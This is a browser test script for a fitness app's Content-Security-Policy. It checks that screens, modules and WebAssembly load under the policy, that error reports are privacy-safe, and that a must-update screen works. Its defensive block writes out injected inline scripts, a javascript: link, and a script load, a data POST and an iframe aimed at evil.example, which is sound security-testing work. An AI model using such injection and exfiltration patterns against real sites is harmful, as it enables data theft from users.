// The Content-Security-Policy in a real browser (build 2, backend, 23 Dec 2026). Desktop Chromium only: the phone's
// web view is NOT covered here (see tools/build-native-web.mjs).
// 1. Every tab and the heavier screens are opened with the policy in force: the browser must report no refusal.
// 2. The camera models' WebAssembly loads under the policy.
// 3. The policy does something: an injected inline script, an inline handler, a script from another site, a send to
//    an unlisted host and a frame from another site are all refused.
// 4. The "must update" screen and the error report work under the policy (they are new on this branch).
// Run: node tests/csp.cjs
const path = require('path'), fs = require('fs');
const { launch, fixClock } = require('./browser.cjs');
const { signUp } = require('./lib/signup.cjs');
const ROOT = process.env.SHRED_ROOT || path.resolve(__dirname, '..');
const TYPES = { '.html': 'text/html', '.js': 'text/javascript', '.mjs': 'text/javascript', '.wasm': 'application/wasm', '.css': 'text/css', '.json': 'application/json', '.svg': 'image/svg+xml', '.png': 'image/png', '.task': 'application/octet-stream' };
let fails = 0, n = 0; const check = (name, ok, got) => { n++; console.log(`${ok ? 'ok  ' : 'FAIL'} ${name}${ok ? '' : `  — ${String(typeof got === 'string' ? got : JSON.stringify(got) ?? '').slice(0, 700)}`}`); if (!ok) fails++; };

(async () => {
  const b = await launch(), errs = [];
  let status = { minBuild: 0 }, outside = [];
  const open = async () => {
    const c = await b.newContext({ viewport: { width: 375, height: 667 }, serviceWorkers: 'block', timezoneId: 'Asia/Dubai' });
    await fixClock(c);
    await c.route('https://shred.local/**', r => {
      let u = new URL(r.request().url()).pathname; if (u === '/') u = '/index.html';
      if (u === '/app-status.json') return r.fulfill({ status: 200, contentType: 'application/json', body: JSON.stringify(status) });
      const f = path.join(ROOT, u); if (!fs.existsSync(f)) return r.fulfill({ status: 404, body: '' });
      r.fulfill({ status: 200, body: fs.readFileSync(f), headers: { 'content-type': TYPES[path.extname(f)] || 'application/octet-stream', 'cache-control': 'no-store' } });
    });
    await c.route(/fonts\.(googleapis|gstatic)\.com/, r => r.fulfill({ status: 200, body: '', headers: { 'content-type': 'text/css' } }));
    await c.route(u => !/^https:\/\/shred\.local\//.test(u.href) && !/fonts\.(googleapis|gstatic)\.com/.test(u.href) && /^https?:/.test(u.href), r => { outside.push(r.request().url()); r.fulfill({ status: 200, body: '', headers: { 'access-control-allow-origin': '*' } }); });
    const p = await c.newPage(); p.on('pageerror', e => errs.push(e.message)); p.on('dialog', d => d.accept());
    await p.addInitScript(() => { window.__csp = []; document.addEventListener('securitypolicyviolation', e => window.__csp.push(`${e.effectiveDirective} ${e.blockedURI} ${e.sourceFile || ''}:${e.lineNumber || ''}`)); });
    return { c, p };
  };
  const violations = p => p.evaluate(() => window.__csp.slice());
  try {
    const { c, p } = await open();
    await p.goto('https://shred.local/'); await p.waitForSelector('#welcome', { state: 'visible', timeout: 20000 }).catch(() => {});
    check('the page is served with the policy', await p.evaluate(() => !!document.querySelector('meta[http-equiv="Content-Security-Policy"]')));
    await signUp(p, { name: 'Sara' });
    check('sign-up completes under the policy with nothing refused', (await violations(p)).length === 0, await violations(p));
    const tabs = await p.evaluate(() => [...new Set([...document.querySelectorAll('.tabs [data-tab], [data-tab]')].map(e => e.dataset.tab))]);
    for (const t of tabs) {
      await p.evaluate(id => document.querySelector(`.tabs [data-tab="${id}"], [data-tab="${id}"]`)?.click(), t); await p.waitForTimeout(900);
      // open what the tab offers one level down: every closed fold, so lazily loaded screens load too
      await p.evaluate(() => { for (const d of document.querySelectorAll('.screen.on details:not([open]), section.on details:not([open])')) { try { d.open = true; } catch {} } }); await p.waitForTimeout(500);
      check(`tab "${t}": nothing refused`, (await violations(p)).length === 0, await violations(p));
    }
    check('five tabs were walked', tabs.length >= 5, tabs);
    // Me / Settings and the chat sheet
    await p.evaluate(() => document.querySelector('#meBtn, [data-go=progress]')?.click()); await p.waitForTimeout(900);
    await p.evaluate(() => document.querySelector('#chatFab')?.click()); await p.waitForTimeout(700);
    check('Me and the chat: nothing refused', (await violations(p)).length === 0, await violations(p));
    // heavier modules by name: each import runs the module's top level under the policy
    const mods = ['js/longevity-ui.js', 'js/bloods-report-plan-ui.js', 'js/hair-ui.js', 'js/scalp-ui.js', 'js/photos-ui.js', 'js/backup-ui.js', 'js/error-report.js', 'js/must-update.js', 'js/hybrid-ui.js', 'js/foodplus-ui.js', 'js/heart3d.js', 'js/sukoon.js', 'js/videos.js', 'js/perflab-ui.js'].filter(f => fs.existsSync(path.join(ROOT, f)));
    const loaded = await p.evaluate(async list => { const out = []; for (const f of list) { try { await import('/' + f); out.push('ok'); } catch (e) { out.push(`${f}: ${e.message}`); } } return out; }, mods);
    check(`${mods.length} lazily loaded modules load under the policy`, loaded.every(x => x === 'ok') && (await violations(p)).length === 0, [loaded.filter(x => x !== 'ok'), await violations(p)]);
    // WebAssembly: the camera tracker's runtime
    const wasm = await p.evaluate(async () => { try { const { FilesetResolver } = await import('/vendor/vision_bundle.mjs'); const fs = await FilesetResolver.forVisionTasks('/vendor/wasm'); const bytes = await (await fetch(fs.wasmBinaryPath)).arrayBuffer(); const mod = await WebAssembly.compile(bytes); return mod instanceof WebAssembly.Module ? 'ok' : 'no module'; } catch (e) { return `${e.name}: ${e.message}`; } });
    check('WebAssembly for the camera models compiles under the policy', wasm === 'ok' && (await violations(p)).length === 0, [wasm, await violations(p)]);
    const worker = await p.evaluate(() => new Promise(res => { try { const w = new Worker(URL.createObjectURL(new Blob(['postMessage(1)'], { type: 'text/javascript' }))); w.onmessage = () => res('ok'); w.onerror = e => res('error ' + e.message); setTimeout(() => res('timeout'), 3000); } catch (e) { res(e.message); } }));
    check('a worker the app makes itself starts', worker === 'ok', worker);
    check('nothing was sent outside the app during the walk', outside.length === 0, outside.slice(0, 5));

    // ---- the policy refuses what it should
    const refused = await p.evaluate(async () => {
      const out = {}; window.__x = 0; const before = window.__csp.length;
      const s = document.createElement('script'); s.textContent = 'window.__x = 1'; document.body.appendChild(s); out.inline = window.__x === 0;
      const d = document.createElement('div'); d.innerHTML = '<img src="data:image/gif;base64,R0lGODlhAQABAAAAACw=" onload="window.__x = 2"><a id="jsl" href="javascript:window.__x=3">x</a>'; document.body.appendChild(d);
      await new Promise(r => setTimeout(r, 300)); d.querySelector('#jsl').click(); await new Promise(r => setTimeout(r, 200)); out.handler = window.__x === 0;
      out.remote = await new Promise(r => { const e = document.createElement('script'); e.src = 'https://evil.example/x.js'; e.onload = () => r(false); e.onerror = () => r(true); document.body.appendChild(e); setTimeout(() => r('timeout'), 3000); });
      out.send = await fetch('https://evil.example/collect', { method: 'POST', body: 'x' }).then(() => false, () => true);
      out.beacon = await fetch('https://abc.supabase.co.evil.example/rest', { method: 'GET' }).then(() => false, () => true);
      out.allowed = await fetch('https://abc.supabase.co/rest/v1/', { method: 'GET' }).then(() => true, () => false);
      try { out.evalBlocked = (0, eval)('1+1') !== 2; } catch { out.evalBlocked = true; }
      try { new Function('return 1')(); out.fnBlocked = false; } catch { out.fnBlocked = true; }
      const f = document.createElement('iframe'); f.src = 'https://evil.example/frame'; document.body.appendChild(f); await new Promise(r => setTimeout(r, 500));
      out.count = window.__csp.length - before; out.frame = window.__csp.some(v => /frame-src/.test(v));
      d.remove(); f.remove(); return out;
    });
    check('an injected inline script does not run', refused.inline === true);
    check('an injected inline handler and a javascript: link do not run', refused.handler === true);
    check('a script from another site is refused', refused.remote === true, refused.remote);
    check('a send to a host that is not listed is refused', refused.send === true && refused.beacon === true);
    check('a send to the coach server\'s kind of address is allowed', refused.allowed === true);
    check('code built from text (eval, new Function) is refused', refused.evalBlocked === true && refused.fnBlocked === true, refused);
    check('a frame from another site is refused', refused.frame === true);
    check('the browser reported each refusal', refused.count >= 6, refused.count);
    check('the only request that left for another site was the allowed one', outside.every(u => /^https:\/\/abc\.supabase\.co\//.test(u)), outside);

    // ---- the error report, under the policy, at 375×667
    await p.evaluate(() => { localStorage.setItem('shred_errors_v1', JSON.stringify([{ at: new Date().toISOString(), type: 'error', message: 'Cannot read "ferritin" of Sara Ahmed sara@example.com 61 kg', where: 'https://shred.local/js/bloods.js:10:2', build: 'shred-qk-v322', started: true }])); });
    await p.evaluate(() => { document.querySelector('#chatClose, .chat-close')?.click(); document.querySelector('#meBtn, [data-go=progress]')?.click(); for (let d = document.querySelector('#diagCard'); d; d = d.parentElement?.closest('details')) d.open = true; document.querySelector('#sendErrors').scrollIntoView({ block: 'center' }); });
    await p.waitForTimeout(500); const sentBefore = outside.length;
    await p.evaluate(() => document.querySelector('#sendErrors').click()); await p.waitForSelector('#errText', { timeout: 8000 });
    const rep = await p.evaluate(() => ({ text: document.querySelector('#errText').textContent, send: !!document.querySelector('#errSend'), share: !!document.querySelector('#errShare'), words: document.querySelector('#errReport').textContent, h: [...document.querySelectorAll('#errReport button')].map(b => Math.round(b.getBoundingClientRect().height)), over: document.documentElement.scrollWidth > window.innerWidth + 1 }));
    check('the report is shown word for word before anything is sent', /Shred error report/.test(rep.text) && /1 entry/.test(rep.text) && /js\/bloods\.js:10:2/.test(rep.text), rep.text);
    check('nothing personal is in it', !/Sara|Ahmed|example\.com|ferritin|61/.test(rep.text), rep.text);
    check('it says nothing is sent until the member chooses', /Nothing is sent until you choose/.test(rep.words));
    check('sending to a server is off: no Send button, Share or Copy only', rep.send === false && rep.share === true);
    check('buttons are 44 px or taller and nothing spills sideways at 375 px', rep.h.every(h => h >= 44) && !rep.over, rep);
    check('opening the report sent nothing anywhere', outside.length === sentBefore);
    await p.evaluate(() => document.querySelector('#errClose').click());
    check('Close puts it away', await p.evaluate(() => document.querySelector('#errReport').hidden));
    check('the must-update screen is not shown while the switch is off', await p.evaluate(() => !document.querySelector('#mustUpdate')));
    check('no page errors in the walk', !errs.length, errs.join(' | '));
    await c.close();

    // ---- the must-update switch, on
    status = { minBuild: 99999 }; errs.length = 0;
    const two = await open(); const q = two.p;
    await q.addInitScript(() => { try { localStorage.setItem('shred_qk_v1', JSON.stringify({ profile: { name: 'Sara', sex: 'female', heightCm: 160, weeklyGoal: 3, signedUp: true }, sessions: [{ at: Date.now() - 864e5, ex: 'squat', reps: 5, kg: 30, note: 'MARK-KEPT' }], scans: [], checkins: [], plan: { days: [1, 3], time: '', place: '' } })); } catch {} });
    await q.goto('https://shred.local/'); await q.waitForSelector('#mustUpdate', { timeout: 20000 }).catch(() => {});
    const mu = await q.evaluate(() => { const w = document.querySelector('#mustUpdate'); if (!w) return null; const btn = w.querySelector('#muBtn'), r = btn.getBoundingClientRect(), top = document.elementFromPoint(180, 600); return { text: w.textContent, cta: w.querySelectorAll('.cta').length, btnH: Math.round(r.height), inView: r.top >= 0 && r.bottom <= window.innerHeight, appInert: !!document.querySelector('body > .app')?.inert, covers: !!top?.closest('#mustUpdate'), over: document.documentElement.scrollWidth > window.innerWidth + 1, role: w.querySelector('[role=alertdialog]') ? 'alertdialog' : '', focus: document.activeElement?.id }; });
    check('switch on (minBuild above this build): the update screen shows', !!mu, 'no #mustUpdate');
    if (mu) {
      check('…with one filled button, "Update now", in view at 375×667 and 44 px or taller', mu.cta === 1 && /Update now/.test(mu.text) && mu.inView && mu.btnH >= 44 && !mu.over, mu);
      check('…it says the records are safe', /records on this phone are safe/.test(mu.text));
      check('…the app behind it cannot be reached (inert, covered) and a screen reader is told', mu.appInert && mu.covers && mu.role === 'alertdialog', mu);
      await q.keyboard.press('Escape'); await q.keyboard.press('Tab'); await q.waitForTimeout(200);
      check('…Escape and Tab do not get past it', await q.evaluate(() => !!document.querySelector('#mustUpdate') && (!document.activeElement || document.activeElement === document.body || !!document.activeElement.closest('#mustUpdate'))));
      check('…nothing on the phone was changed', await q.evaluate(() => /MARK-KEPT/.test(localStorage.getItem('shred_qk_v1') || '')));
      check('…and nothing was refused by the policy', (await violations(q)).length === 0, await violations(q));
    }
    await two.c.close();
    // a status file that is broken: the app carries on
    status = 'not json at all';
    const three = await open(); await three.p.goto('https://shred.local/'); await three.p.waitForTimeout(4000);
    check('a broken status file never blocks the app', await three.p.evaluate(() => !document.querySelector('#mustUpdate')));
    await three.c.close();
  } catch (e) { check('test ran', false, e.stack); }
  await b.close();
  console.log(fails ? `csp: ${fails} FAILED of ${n}` : `csp: all ${n} pass`); process.exit(fails ? 1 : 0);
})();
